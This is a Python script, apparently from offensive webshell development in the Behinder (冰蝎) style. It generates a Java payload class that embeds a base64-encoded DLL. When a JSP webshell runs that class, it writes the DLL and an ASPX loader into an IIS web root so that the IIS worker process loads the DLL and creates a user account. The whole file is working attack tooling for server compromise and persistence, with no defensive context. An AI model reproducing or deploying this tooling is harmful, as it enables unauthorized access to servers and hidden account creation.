# -*- coding: utf-8 -*-
# 生成 Wfx3.java：内嵌 AddUserJsp2.dll(base64) + add_loader.aspx(模板逐行 java-escape)
import base64

dll = open(r"C:\Users\len\AppData\Local\Temp\aestest\AddUserJsp2.dll", "rb").read()
b64 = base64.b64encode(dll).decode()
tpl_lines = open(r"D:\冰蝎二开\work\jsp-connect\add_loader_template.txt", "r", encoding="utf-8").read().splitlines()


def jesc(s):
    # python 字符串 -> java 字符串字面量文本
    return s.replace("\\", "\\\\").replace('"', '\\"')


# java 源码里的 windows 路径：运行时需要单反斜杠，源码层 2 个
dll_path_java = "C:" + "\\\\" + "inetpub" + "\\\\" + "wwwroot" + "\\\\" + "vmtest" + "\\\\" + "add.dll"

lines = []
lines.append("// Wfx3: JSP shell writes add.dll + add_loader.aspx; w3wp performs Assembly.Load account creation (t_360ashx2 proven channel). --release 8")
lines.append("public class Wfx3 extends ClassLoader implements Runnable {")
lines.append("    public Object Request;")
lines.append("    public Object Response;")
lines.append("    public Object Session;")
lines.append('    static final String DLL_B64 = "' + b64 + '";')
lines.append("    public boolean equals(Object obj) {")
lines.append("        try {")
lines.append("            this.fillContext(obj);")
lines.append("            byte[] dll = java.util.Base64.getDecoder().decode(DLL_B64);")
lines.append('            java.io.FileOutputStream f1 = new java.io.FileOutputStream("' + dll_path_java + '");')
lines.append("            f1.write(dll); f1.close();")
lines.append('            java.io.FileOutputStream f2 = new java.io.FileOutputStream("' + dll_path_java.replace("add.dll", "add_loader.aspx") + '");')
lines.append("            StringBuilder sb = new StringBuilder();")
for ln in tpl_lines:
    lines.append('            sb.append("' + jesc(ln) + '\\n");')
lines.append("            f2.write(sb.toString().getBytes(\"US-ASCII\")); f2.close();")
lines.append('            String msg = "WFX3-OK dll=" + dll.length + "B aspx=" + sb.length() + "B";')
lines.append('            Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);')
lines.append('            so.getClass().getMethod("write", new Class[]{byte[].class}).invoke(so, new Object[]{msg.getBytes("UTF-8")});')
lines.append('            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);')
lines.append('            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);')
lines.append("        } catch (Exception e) {")
lines.append("            try {")
lines.append('                Object resp = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);')
lines.append('                Object w = resp.getClass().getMethod("getWriter", new Class[0]).invoke(resp, new Object[0]);')
lines.append('                w.getClass().getMethod("println", new Class[]{String.class}).invoke(w, new Object[]{"WFX3_ERR:" + e.toString()});')
lines.append("            } catch (Exception e2) {}")
lines.append("        }")
lines.append("        return true;")
lines.append("    }")
lines.append("    private void fillContext(Object obj) throws Exception {")
lines.append('        String cn = obj.getClass().getName();')
lines.append('        if (cn.indexOf("PageContext") >= 0) {')
lines.append('            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);')
lines.append('            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);')
lines.append('            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);')
lines.append("        } else {")
lines.append("            java.util.Map m = (java.util.Map) obj;")
lines.append('            this.Session = m.get("session"); this.Response = m.get("response"); this.Request = m.get("request");')
lines.append("        }")
lines.append("    }")
lines.append("    public void run() {}")
lines.append("}")
open(r"D:\冰蝎二开\work\jsp-connect\Wfx3.java", "w", encoding="utf-8").write("\n".join(lines) + "\n")
print("Wfx3.java OK, dll b64 len=", len(b64))
